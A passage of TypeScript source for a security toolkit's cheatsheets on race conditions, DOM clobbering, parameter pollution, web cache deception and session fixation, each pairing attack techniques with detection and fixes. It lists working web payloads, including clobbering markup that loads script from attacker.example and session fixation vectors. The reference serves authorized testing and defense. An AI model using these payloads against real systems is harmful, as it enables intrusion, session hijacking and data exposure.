                        'Function-level checks are applied to regular controllers, not only /admin',
                        'Creation, modification and deletion are protected, not just reads',
                        'Batch and bulk endpoints check authorization per object',
                        'GraphQL resolvers enforce authorization per field and per object',
                        'Object ids are random and unpredictable (UUIDs) as defense in depth',
                        'Two-account and anonymous replay tests pass',
                        'Authorization regression tests are added for every protected endpoint',
                        'Multi-tenant queries are scoped to the authenticated tenant',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                bola: 'BOLA — Object Level',
                bfla: 'BFLA — Function Level',
                identifier: 'Object & Identifier Swaps',
                authz: 'Authorization Context',
                tests: 'Testing Methodology',
                detection: 'Detection & Checklist',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('API BOLA / BFLA Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'API BOLA / BFLA' }),
    },

    // =================RACE CONDITIONS=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'race-conditions-cheatsheet',
        name: 'Race Conditions Cheatsheet',
        description: 'Race condition classes, exploitation techniques and concurrency checklists (for authorized testing)',
        category: 'security',
        keywords: ['race', 'condition', 'concurrency', 'toctou', 'single-packet', 'turbo-intruder', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Limit Overrun', value: 'limit' },
                    { label: 'Check-Then-Act / TOCTOU', value: 'checks' },
                    { label: 'Hidden Multi-Step', value: 'hidden' },
                    { label: 'Multi-Endpoint', value: 'multi' },
                    { label: 'Single-Endpoint', value: 'single' },
                    { label: 'Partial Construction', value: 'partial' },
                    { label: 'Synchronization Techniques', value: 'techniques' },
                    { label: 'Methodology & Checklist', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                limit: {
                    title: 'Limit Overrun',
                    items: [
                        'Redeem a single-use gift card multiple times in parallel',
                        'Apply a promotional code twice',
                        'Apply a promotional code N times in quick succession',
                        'Withdraw or transfer cash in excess of account balance',
                        'Overdraw a limit',
                        'Multiple spending of a gift card',
                        'Multiple voting on the same target',
                        'Rate a product multiple times',
                        'Register multiple users with one invitation',
                        'Reuse a single CAPTCHA solution',
                        'Bypass anti-brute-force rate limits',
                        'Bypass 2FA / OTP attempt limits',
                        'Temporary sub-state between check and update',
                    ],
                },
                checks: {
                    title: 'Check-Then-Act / TOCTOU',
                    items: [
                        'Steps: check quota → perform action → record usage',
                        'Steps: check discount unused → apply discount → mark used',
                        'Send parallel requests before record_usage completes',
                        'Race window between checking and updating a shared record',
                        'TOCTOU on file checks vs file reads/writes',
                        'Check password reset token then consume it in parallel',
                        'Check email confirmation then confirm in parallel',
                        'Check inventory then reserve it in parallel',
                        'Check payment then confirm order in parallel',
                        'Check balance then transfer in parallel',
                    ],
                },
                hidden: {
                    title: 'Hidden Multi-Step',
                    items: [
                        'MFA login: session[userid]=victim; session[enforce_mfa]=true; send protected request before enforce_mfa is set',
                        'MFA bypass variation: send login request plus authenticated request in parallel',
                        'Flawed MFA: forced browsing after first authentication before second factor',
                        'Single-endpoint password reset collision on shared session',
                        'session[reset-user]=victim + session[reset-token]=attacker-token final state',
                        'Race parallel password resets for two different users on the same session',
                        'Email address confirmation or other email-based operations in a background thread',
                        'Inject empty string or null to match an uninitialized value',
                        'Partial construction: created user but api_key not yet set',
                        'Partial construction: created user but password hash not yet set',
                        'api-key[]= (PHP empty array) during the race window',
                        'api-key[]=foo&api-key[]=bar during the race window',
                        'api-key[key]=value (nested) during the race window',
                        'param[]=foo / param[]=foo&param[]=bar PHP array syntax',
                        'Ruby on Rails param[key] producing nested nil values',
                        'Race object creation in multiple steps: create record then set fields',
                    ],
                },
                multi: {
                    title: 'Multi-Endpoint',
                    items: [
                        'Add item to cart → pay → add item before order confirmation',
                        'Add item during race window between payment validation and order confirmation',
                        'Confirm order with a changed cart',
                        'State machine transitions out of order',
                        'Race requests to multiple endpoints in parallel',
                        'Align race windows across endpoints',
                        'Connection warming: send innocuous GET homepage before attack',
                        'Connection warming with Turbo Intruder',
                        'Endpoint-specific processing delays',
                        'Send filler requests to trigger rate/resource limits that introduce server-side delay',
                        'Separate connections per request to test session locking',
                    ],
                },
                single: {
                    title: 'Single-Endpoint',
                    items: [
                        'Send parallel requests to one endpoint with different values',
                        'Password reset storing user id + token in session; parallel resets for two users',
                        'Single-endpoint collision on email confirmation',
                        'Check session-based locking mechanisms',
                        'PHP native session handler processes one request per session at a time',
                        'Framework request locking can mask vulnerabilities; test with separate session tokens',
                        'Use a different session token per parallel request',
                    ],
                },
                partial: {
                    title: 'Partial Construction',
                    items: [
                        'Object created in multiple steps; exploit temporary middle state',
                        'User created before API key is initialized',
                        'User created before password hash is initialized',
                        'Empty string / null / [] matching uninitialized database values',
                        'Inject value returned for uninitialized field to bypass security checks',
                        'GET /api/user/info?user=victim&api-key[]=',
                        'GET /api/user/info?user=victim&api-key[]=foo',
                        'Race registration with injected matching uninitialized value',
                    ],
                },
                techniques: {
                    title: 'Synchronization Techniques',
                    items: [
                        'HTTP/1.1 last-byte synchronization: send all but last byte, then release',
                        'Send last byte of each request together to remove network jitter',
                        'HTTP/2 single-packet attack: ~20-30 requests completed in one packet',
                        'Remove network jitter; mitigate server-side jitter with volume',
                        'Burp Repeater group: Send group in parallel',
                        'Burp Repeater HTTP/1 uses last-byte synchronization; HTTP/2 uses single-packet attack',
                        'Send 20 parallel duplicates in Burp Repeater',
                        'Turbo Intruder: concurrentConnections=30, requestsPerConnection=30, pipeline=False',
                        'Turbo Intruder gates: engine.queue(req, gate="race1"); engine.openGate("race1")',
                        'race-single-packet-attack.py: Engine.BURP2, concurrentConnections=1, gate',
                        'h2spacex, Raceocat, PortSwigger Turbo Intruder',
                        'Smashing the state machine research (PortSwigger)',
                        'Time-sensitive token forging with precisely timed requests',
                    ],
                },
                detection: {
                    title: 'Methodology & Checklist',
                    items: [
                        '1 — Predict potential collisions: security-critical endpoints with shared records',
                        'Ask whether two or more requests touch the same record',
                        'Ask whether a single request passes through hidden sub-states',
                        '2 — Probe for clues: benchmark sequential vs parallel; watch any deviation',
                        'Check responses, content, timing, emails, and downstream effects',
                        'Use Send group in sequence (separate connections) then in parallel',
                        'Use a cache buster / unique values per request',
                        '3 — Prove the concept: reproduce reliably; remove superfluous requests',
                        'Prioritize endpoints where collision affects money, auth, roles, inventory',
                        'Check single-use, rate-limited, checkout, invite, redeem, transfer, vote',
                        'Check reset, confirm, verify, register, upload, publish flows',
                        'Fix: atomic check+update in one DB transaction',
                        'Fix: SELECT FOR UPDATE / FOR SHARE / atomic UPDATE',
                        'Fix: uniqueness constraints, idempotency keys, locks',
                        'Fix: atomic rate limiting',
                        'Fix: check+consume token atomically',
                        'Fix: avoid split state across storage layers; avoid per-property session updates',
                        'Fix: batch session updates; framework session consistency',
                        'Fix: idempotent operations',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                limit: 'Limit Overrun',
                checks: 'Check-Then-Act / TOCTOU',
                hidden: 'Hidden Multi-Step',
                multi: 'Multi-Endpoint',
                single: 'Single-Endpoint',
                partial: 'Partial Construction',
                techniques: 'Synchronization Techniques',
                detection: 'Methodology & Checklist',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('Race Conditions Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'Race Conditions' }),
    },

    // =================DOM CLOBBERING=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'dom-clobbering-cheatsheet',
        name: 'DOM Clobbering Cheatsheet',
        description: 'DOM clobbering payloads, gadgets, sanitizer and CSP checks (for authorized testing)',
        category: 'security',
        keywords: ['dom', 'clobbering', 'javascript', 'xss', 'sanitizer', 'csp', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Payloads', value: 'payloads' },
                    { label: 'Common Targets & Gadgets', value: 'targets' },
                    { label: 'Multi-Level & Collections', value: 'depth' },
                    { label: 'Sanitizer & CSP', value: 'sanitizers' },
                    { label: 'Detection & Checklist', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                payloads: {
                    title: 'Payloads',
                    items: [
                        `<a id=x href="javascript:alert(1)"></a>`,
                        `<a id=x href="https://attacker.example/"></a>`,
                        `<a id=x href="cid:Clobbered"></a>`,
                        `<a id=x name=y href="Clobbered"></a><a id=x></a>`,
                        `<a id=x name=y href="Clobbered"></a><a id=x name=z href="x"></a>`,
                        `<form id=x><output id=y>Clobbered</output></form>`,
                        `<form id=x name=x></form>`,
                        `<img name=x src="x">`,
                        `<embed name=x src="x">`,
                        `<html id="cdnDomain">Clobbered</html>`,
                        `<svg><body id=cdnDomain>Clobbered</body></svg>`,
                        `<a id=x href="ftp:Clobbered-username:Clobbered-password@a">`,
                        `<a id=redirectTo href="javascript:alert(1)"></a>`,
                        `<a id=redirectTo href="https://attacker.example/"></a>`,
                        `<a id=config></a><a id=config name=url href="https://attacker.example/payload.js"></a>`,
                        `<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:&quot;onerror=alert(1)//">`,
                        `<a id=x href="Firefox<>"></a>`,
                    ],
                },
                targets: {
                    title: 'Common Targets & Gadgets',
                    items: [
                        `window.x / document.x / global x`,
                        `window.config.url / document.config.url`,
                        `let src = window.config.url || "script.js"; script.src = src`,
                        `let redirectTo = window.redirectTo || "/profile/"; location.assign(redirectTo)`,
                        `let base = window.baseUrl || "/"`,
                        `let apiEndpoint = window.apiUrl || "/api"`,
                        `let src = document.scripts || "script.js"`,
                        `let sanitizeConfig = window.sanitizeConfig || {}`,
                        `x.href / x.src / x.action / x.value / x.innerHTML`,
                        `document.getElementById("x").innerText`,
                        `document.getElementById("x").innerHTML`,
                        `document.forms`,
                        `document.location`,
                        `document.querySelector(...)`,
                        `window.location / document.location || fallback`,
                        `Named property access shadows built-in APIs and developer variables`,
                        `Clobbered script src or JSONP callback`,
                        `Clobbered CSS/JS URL loaded dynamically`,
                        `Clobbered CSP-related configuration`,
                        `CSP bypass via DOM clobbering`,
                        `Hijacking service workers via DOM clobbering`,
                        `DOM Clobbering strikes back`,
                    ],
                },
                depth: {
                    title: 'Multi-Level & Collections',
                    items: [
                        `<a id=x name=y href="Clobbered"></a>  → x.y`,
                        `<a id=x name=y href="Clobbered"></a><a id=x></a>  → x.y`,
                        `<form id=x name=y><input id=z></form><form id=x></form>  → x.y.z`,
                        `<form id=x><input id=y name=z><input id=y></form>  → x.y.forEach(...) (Chrome)`,
                        `<form id=x><input id=y name=z><input id=y></form>  → x.y forEach clobbering`,
                        `<iframe name=a srcdoc="<iframe srcdoc='<a id=c name=d href=cid:Clobbered>test</a><a id=c>' name=b>"></iframe><style>@import '//portswigger.net';</style>  → a.b.c.d`,
                        `Clobbering x.y.value`,
                        `Clobbering x.y.z - 3 levels deep`,
                        `Clobbering a.b.c.d - more than 3 levels`,
                        `Duplicate ids create DOM collections`,
                        `Duplicate id + name attributes create DOM collection`,
                        `Duplicate name attribute on nested elements`,
                        `<a id=x name=x><a id=x name=xyz href=123></a></a>`,
                    ],
                },
                sanitizers: {
                    title: 'Sanitizer & CSP',
                    items: [
                        `DOMPurify SANITIZE_DOM (enabled by default): remove collisions with built-in APIs/properties`,
                        `DOMPurify SANITIZE_NAMED_PROPS: true → prefix named properties with user-content-`,
                        `DOMPurify.sanitize(dirty, {SANITIZE_NAMED_PROPS: true})`,
                        `Sanitizer API: sanitizer.removeAttribute("id"); sanitizer.removeAttribute("name")`,
                        `Sanitizer API: element.setHTML(input, {sanitizer}) when supported; no unsanitized fallback`,
                        `Completely remove id and name from untrusted markup`,
                        `Namespace isolation: prefix id/name with a constant string`,
                        `Check injected markup for collisions against existing DOM`,
                        `Check allowlists for id, name, href, src`,
                        `Block dangerous protocols: javascript:, data:, vbscript:`,
                        `DOMPurify allows cid: which may not encode double quotes (check version/config)`,
                        `CSP: restrict script sources; strict-dynamic + nonce; trusted scripts only`,
                        `CSP bypass via DOM clobbering; verify CSP + sanitizer together`,
                        `Apply HTML sanitization before insertion; test post-sanitization`,
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        `Requires any kind of HTML injection in the page`,
                        `Search for window.X, document.X, and bare global X reads`,
                        `Search for || fallbacks on window/document/global values`,
                        `Search for document.getElementById(...).X without type checks`,
                        `Check explicit variable declarations (let/const/var)`,
                        `Do not use document/window for global variables`,
                        `Validate type checking on clobbered values; expect element objects`,
                        `Do not trust built-in APIs before validation`,
                        `Use strict mode; limit scope; use unique production names; encapsulate`,
                        `Freeze application configuration objects`,
                        `Inject test payloads; check console errors and resulting DOM`,
                        `DOMClobbering payload lists (domclob.xyz); DOM Explorer`,
                        `Test after sanitization, not just before`,
                        `Check sanitizer output for colliding id/name attributes`,
                        `Check CSP as defense in depth, not a complete fix`,
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                payloads: 'Payloads',
                targets: 'Common Targets & Gadgets',
                depth: 'Multi-Level & Collections',
                sanitizers: 'Sanitizer & CSP',
                detection: 'Detection & Checklist',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('DOM Clobbering Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'DOM Clobbering' }),
    },

    // =================HTTP PARAMETER POLLUTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'hpp-cheatsheet',
        name: 'HTTP Parameter Pollution Cheatsheet',
        description: 'Duplicate, array, encoded and separator parameter pollution payloads plus server parsing table (for authorized testing)',
        category: 'security',
        keywords: ['hpp', 'parameter', 'pollution', 'duplicate', 'query', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Duplicate Parameters', value: 'duplicate' },
                    { label: 'Array & Nested Injection', value: 'arrays' },
                    { label: 'Encoded & Separator Variants', value: 'encoded' },
                    { label: 'Server Parsing Differences', value: 'server' },
                    { label: 'Injection Contexts', value: 'contexts' },
                    { label: 'Detection & Checklist', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                duplicate: {
                    title: 'Duplicate Parameters',
                    items: [
                        'param=value1&param=value2',
                        'param=value1&param=value2&param=value3',
                        '/app?debug=false&debug=true',
                        '/transfer?amount=1&amount=5000',
                        'id=1&id=2',
                        'user_id=hacker_id&user_id=victim_id',
                        'id=1&id=124',
                        'role=user&role=admin',
                        'is_admin=false&is_admin=true',
                        'redirect_uri=https://safe.example&redirect_uri=https://attacker.example',
                        'response_type=code&response_type=token',
                        'scope=openid&scope=admin',
                    ],
                },
                arrays: {
                    title: 'Array & Nested Injection',
                    items: [
                        'param[]=value1',
                        'param[]=value1&param[]=value2',
                        'param[]=value1&param=value2',
                        'param=value1&param[]=value2',
                        'param[]=value1&param[]=value2&param[]=value3',
                        'param[key1]=value1&param[key2]=value2',
                        'param[key]=value',
                        'param[]=',
                        'param[]=foo&param[]=bar',
                        'id[]=1&id[]=2',
                        'id[a]=1',
                        'id[key]=value',
                        '{"test":"user","test":"admin"}',
                        '{"id":1,"id":2}',
                        '{"test":"user","test":"admin"} duplicate JSON keys',
                        'param=value1&param=value2&param[]=value3',
                    ],
                },
                encoded: {
                    title: 'Encoded & Separator Variants',
                    items: [
                        'param=value1%26other=value2',
                        'param=value1%26param=value2',
                        'param=value1%26param%3dvalue2',
                        'param=value1%00param=value2',
                        'param=value1%0aparam=value2',
                        'param=value1%0dparam=value2',
                        'id=1;id=2',
                        'id=1;id=2;id=3',
                        'id=1,id=2',
                        'id=1|id=2',
                        '?id=1&id=2#id=3',
                        'id=1&id=2 in query; id=2 in body',
                        'Query + body duplicates across POST form and JSON',
                        'URL-encoded key names',
                        'Double URL-encoded separators (%2526)',
                        'Unicode-encoded separators',
                    ],
                },
                server: {
                    title: 'Server Parsing Differences',
                    items: [
                        'When ?par1=a&par1=b:',
                        'ASP.NET/IIS → All occurrences a,b',
                        'ASP/IIS → All occurrences a,b',
                        'Golang net/http r.URL.Query().Get → First occurrence a',
                        'Golang net/http r.URL.Query()["param"] → All occurrences [a b]',
                        'IBM HTTP Server → First occurrence a',
                        'IBM Lotus Domino → First occurrence a',
                        'JSP Servlet/Tomcat → First occurrence a',
                        'mod_wsgi (Python)/Apache → First occurrence a',
                        'Nodejs → All occurrences a,b (verify framework)',
                        'Perl CGI/Apache → First occurrence a',
                        'PHP/Apache → Last occurrence b',
                        'PHP/Zues → Last occurrence b',
                        'Python Django → Last occurrence b',
                        'Python Flask → First occurrence a',
                        'Python/Zope → All occurrences in array [a b]',
                        'Ruby on Rails → Last occurrence b',
                    ],
                },
                contexts: {
                    title: 'Injection Contexts',
                    items: [
                        'WAF pattern checks vs application logic discrepancy',
                        'HPP for SQL injection across duplicate params',
                        'HPP for XSS across duplicate params',
                        'HPP for LFI / path traversal across duplicate params',
                        'Split an attack vector between multiple instances of a parameter',
                        'Bypass pattern-based security mechanisms',
                        'OAuth redirect_uri duplication',
                        'OAuth response_type / scope duplication',
                        'OAuth client_id / client_secret confusion',
                        'CSRF token duplication',
                        'Password reset token duplication',
                        'Role / permission fields + mass assignment',
                        'X-Original-URL / X-Rewrite-URL',
                        'X-Forwarded-Host',
                        'X-Forwarded-For',
                        'Parameter pollution chains: id=1&id=2&id=1=3',
                        'Client-side HPP in JavaScript query parsers',
                        'Server-side HPP in APIs and WAFs',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Send duplicate keys with distinguishable values; see which value wins',
                        'Test first-occurrence vs last-occurrence vs concatenation vs array',
                        'Test query-only, body-only, and query + body collisions',
                        'Test array syntax id[] id[key] id[key1] id[key2]',
                        'Test comma and semicolon separators',
                        'Test URL-encoded separators and double encoding',
                        'Test JSON duplicate keys',
                        'Test Content-Type switches',
                        'Test different HTTP methods',
                        'Test a controlled canary value per occurrence',
                        'Benchmark a single param first, then duplicate',
                        'Burp Suite Repeater; OWASP ZAP interception',
                        'Document per-framework parsing behavior',
                        'Reject duplicate keys where a single value is expected',
                        'Canonicalize parsing; validate types; do not concatenate silently',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                duplicate: 'Duplicate Parameters',
                arrays: 'Array & Nested Injection',
                encoded: 'Encoded & Separator Variants',
                server: 'Server Parsing Differences',
                contexts: 'Injection Contexts',
                detection: 'Detection & Checklist',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('HTTP Parameter Pollution Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'HTTP Parameter Pollution' }),
    },

    // =================WEB CACHE DECEPTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'web-cache-deception-cheatsheet',
        name: 'Web Cache Deception Cheatsheet',
        description: 'Web cache deception payloads across extension, delimiter, normalization and directory discrepancies (for authorized testing)',
        category: 'security',
        keywords: ['cache', 'deception', 'cdn', 'web', 'path', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Payloads', value: 'payloads' },
                    { label: 'Static Extension', value: 'extension' },
                    { label: 'Delimiter Discrepancies', value: 'delimiters' },
                    { label: 'Normalization', value: 'normalization' },
                    { label: 'Static Directory', value: 'directory' },
                    { label: 'Detection & Checklist', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                payloads: {
                    title: 'Payloads',
                    items: [
                        'https://example.com/home.php/non-existent.css',
                        'https://example.com/myaccount/home/malicious.css',
                        'https://example.com/myaccount/home/',
                        'https://example.com/app/conversation/.js?test',
                        'https://example.com/app/conversation/;.js',
                        'https://example.com/api/auth/session.css',
                        'https://example.com/api/auth/session/non-existent.css',
                        'https://example.com/profile/style.css',
                        'https://example.com/settings/profile;script.js',
                        'https://example.com/account/style.css',
                        'https://example.com/wcd/..%2fprofile',
                    ],
                },
                extension: {
                    title: 'Static Extension',
                    items: [
                        'Append .css to a dynamic sensitive URL',
                        'Append .js to a dynamic sensitive URL',
                        'Append .jpg / .jpeg / .png / .gif / .svg / .ico',
                        'Append .pdf / .txt / .xml / .json',
                        'Append a non-existent static filename after a dynamic segment',
                        'Create ambiguous request for sensitive content with static extension',
                        'Cache rules matching .css / .js / other static file extensions',
                        'CDN default caches by extension, not MIME type',
                        'Origin serves dynamic content for a URL cache treats as static',
                        'Cloudflare: .jpg .css .js .gif .svg .pdf .ico .json .zip etc. (check product list); Cache Deception Armor verifies extension vs Content-Type',
                        'Cloudflare Cache Deception Armor not enabled by default',
                        'Bypass attempts: avif/octet-stream cases (version-dependent; verify)',
                        'Match static extension cache rules with path mapping discrepancy',
                        'Match static extension cache rules with delimiter discrepancy',
                        'Match static extension cache rules with normalization discrepancy',
                    ],
                },
                delimiters: {
                    title: 'Delimiter Discrepancies',
                    items: [
                        '/path/<dynamic-resource>;<static-resource>',
                        '/settings/profile;script.js',
                        '/settings/profile;.js',
                        '/settings/profile;.css',
                        '/api/auth/session;.js',
                        '/account;x.css',
                        '/home;x.css',
                        '/home?x.css',
                        '/home#x.css',
                        '/home,x.css',
                        '/home.x.css',
                        '/home%3Bx.css',
                        '/home%3bx.css',
                        '/home%3Fx.css',
                        '/home%2Cx.css',
                        '/home%2Ex.css',
                        'Origin truncates at delimiter; cache keys full URL',
                        'Origin strips suffix after ; ? , : ! $ & \' ( ) * + - . / < = > @ [ ] ^ _ ` { | } ~',
                        'Cache and origin disagree on delimiter characters',
                        'Delimiter decoding discrepancies (URL-encoded delimiters)',
                        'Delimiter list (PortSwigger): ! " # $ % & \' ( ) * + , - . / : ; < = > ? @ [ \\ ] ^ _ ` { | } ~',
                        'URL-encoded list: %21 %22 %23 %24 %25 %26 %27 %28 %29 %2A %2B %2C %2D %2E %2F %3A %3B %3C %3D %3E %3F %40 %5B %5C %5D %5E %5F %60 %7B %7C %7D %7E',
                    ],
                },
                normalization: {
                    title: 'Normalization Discrepancies',
                    items: [
                        '/wcd/..%2fprofile',
                        '/wcd/..%2fprofile.css',
                        '/account/..%2fhome.css',
                        '/account/..%2fhome',
                        '/account/../profile',
                        '/account/..%2fprofile',
                        '/static/..%2fprofile',
                        '/assets/../profile',
                        '/profile%2fstyle.css',
                        '/profile%2Fstyle.css',
                        '/profile/%2e%2e%2fx.css',
                        '/profile%5cstyle.css',
                        '/profile%00.css (if parser accepts NUL; verify)',
                        'Origin resolves path traversal; cache keys unnormalized URL',
                        'Cache resolves path traversal; origin keys raw URL',
                        'Cache normalization vs origin normalization discrepancy',
                        'Detect normalization by origin server; detect normalization by cache server',
                        'Append static extension to a path containing ..%2f',
                        'Dot-segment removal differences',
                        'URL-decoding differences between cache key and origin',
                        'Case sensitivity differences',
                        'Backslash vs forward slash normalization',
                    ],
                },
                directory: {
                    title: 'Static Directory Rules',
                    items: [
                        'Cache rules matching URL prefixes such as /static, /assets, /public',
                        '/static/../profile',
                        '/static/..%2fprofile',
                        '/static/x.css where dynamic content returned',
                        '/assets/../account',
                        '/assets/..%2faccount',
                        '/public/..%2fapi/auth/session',
                        'Match /static prefix but origin maps outside /static',
                        'Static directory cache rule + path mapping discrepancy',
                        'Static directory cache rule + normalization discrepancy',
                        'File name rules: robots.txt, favicon.ico, index.html',
                        'Probe which directory prefixes are cached',
                    ],
                },
                detection: {
                    title: 'Detection & Checklist',
                    items: [
                        'Identify target endpoint returning dynamic response containing sensitive information',
                        'Focus on GET, HEAD, OPTIONS (non-state-changing) endpoints',
                        'Review response bodies in Burp; check hidden sensitive data, not just rendered page',
                        'Identify URL-path parsing discrepancy: map URLs to resources',
                        'Identify delimiter discrepancies',
                        'Identify normalization discrepancies',
                        'Craft malicious URL; victim accesses it; then fetch same URL as attacker',
                        'Confirm response comes from cache; confirm victim data stored',
                        'Confirm from a separate session',
                        'X-Cache: hit / miss / dynamic / refresh',
                        'Age header',
                        'Cache-Control: public with max-age > 0',
                        'Response time difference (cache hit faster)',
                        'Unique query-string cache buster per request',
                        'Param Miner "Add dynamic cachebuster"',
                        'Cache keys include URL path + query parameters; check extra keys (headers/content type)',
                        'Known cache rules: static extension / static directory / file name / custom',
                        'Prevention: no-store on dynamic; no caching of personalized responses; Cache-Control private',
                        'Prevention: match cache keys to origin semantics; verify extension vs Content-Type; Vary',
                        'Prevention: normalize + reject ambiguous URLs; restrict delimiters; CDN Cache Deception Armor',
                        'Distinguish web cache deception from web cache poisoning',
                    ],
                },
            };

            const categoryLabels: Record<string, string> = {
                all: 'All Categories',
                payloads: 'Payloads',
                extension: 'Static Extension',
                delimiters: 'Delimiter Discrepancies',
                normalization: 'Normalization',
                directory: 'Static Directory',
                detection: 'Detection & Checklist',
            };

            const selected: CheatsheetSection[] = category === 'all'
                ? Object.values(sections)
                : [sections[category]].filter((section): section is CheatsheetSection => Boolean(section));

            return cheatsheetResult('Web Cache Deception Cheatsheet', selected, {
                context: [{ label: 'Category', value: categoryLabels[category] ?? category }],
            });
        }, { label: 'Web Cache Deception' }),
    },

    // =================SESSION FIXATION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'session-fixation-cheatsheet',
        name: 'Session Fixation Cheatsheet',
        description: 'Session fixation vectors, session ID inventory and rotation checks (for authorized testing)',
        category: 'security',
        keywords: ['session', 'fixation', 'cookie', 'sessionid', 'login-csrf', 'payload'],
        informational: true,
        recipeCompatible: false,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Fixation Vectors', value: 'payloads' },
                    { label: 'Session IDs & Cookies', value: 'ids' },
                    { label: 'Attack Flow', value: 'flow' },
                    { label: 'Rotation & Framework Checks', value: 'rotation' },
                    { label: 'Detection & Checklist', value: 'detection' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections: Record<string, CheatsheetSection> = {
                payloads: {
                    title: 'Fixation Vectors',
                    items: [
                        '<img src="https://target.example/login?PHPSESSID=ATTACKER_ID">',
                        '<a href="https://target.example/?sessionid=ATTACKER_ID">Click</a>',
                        'GET /login?sessionid=ATTACKER_ID',
                        'GET /?PHPSESSID=ATTACKER_ID',
                        'POST login with sessionid=ATTACKER_ID',
                        'Cookie: PHPSESSID=ATTACKER_ID injected before login',
                        'Cookie: JSESSIONID=ATTACKER_ID injected before login',
                        'Cookie: ASP.NET_SessionId=ATTACKER_ID injected before login',
                        'Set-Cookie injection on an attacker-controlled subdomain',
                        'Set-Cookie: PHPSESSID=ATTACKER_ID from a trusted subdomain',
                        `Document.cookie = 'PHPSESSID=ATTACKER_ID' before login`,
                        'Meta refresh / iframe to attacker-set session link',
                        'Login CSRF with attacker session id',
                        'Attacker-set session id planted before victim authentication',
                        'Session id in URL query, GET, POST body, hidden form field, custom header',
                        'Session id in URL rewriting',
                    ],
                },
                ids: {
                    title: 'Session IDs & Cookies',
                    items: [
                        'PHPSESSID',
                        'JSESSIONID',
                        'ASP.NET_SessionId',
                        'connect.sid',
                        'sessionid',
                        'session_id',
                        'session',
                        'sid',
                        'SESSIONID',
                        'SESSION_ID',
                        'CFID / CFTOKEN',
                        'laravel_session',
                        'ci_session',
                        'node_session',
                        'express.sid',
                        'Session id passed in query string exposes id in links, logs, Referer',
                        'Check cookie name, path, domain, expiry',
                        'HttpOnly cookie attribute',
                        'Secure cookie attribute',
                        'SameSite=Lax / Strict / None',
                        '__Host- session cookie prefix',
                        '__Secure- session cookie prefix',
                        'Session id generated by framework; random 128+ bit CSPRNG; unique',
                        'Session id carries no PII or app data; server holds session data',
                    ],
                },
                flow: {
                    title: 'Attack Flow',
                    items: [
                        '1 — Attacker obtains a valid anonymous session id from target',
                        '2 — Attacker forces victim to use it (URL param, cookie injection, subdomain, login CSRF, XSS)',
                        '3 — Victim authenticates with attacker-known id',
                        '4 — If id is not rotated on privilege change, attacker uses the now-authenticated session',
                        'Session fixation works when an attacker can force a known session identifier on a user',
                        'Session fixation works when the user then authenticates against the server using that id',
                        'Session fixation works when the id is not invalidated / rotated after login',
                        'Check predictable session identifiers',
                        'Check whether existing session id is invalidated prior to authorizing a new user session',
                    ],
                },
                rotation: {
                    title: 'Rotation & Framework Checks',
                    items: [
                        'Invalidate existing session ids prior to authorizing a new user session',
                        'Renew session id after any privilege level change',
                        'Rotate session id on login, logout, re-authentication, password change, email change',
                        'Rotate session id when role/group/scope changes',
                        'Regenerate session id on MFA completion',
                        'Do not reuse pre-login session ids for authenticated session',
                        'Invalidate old server-side session; clear old cookie; issue fresh id',
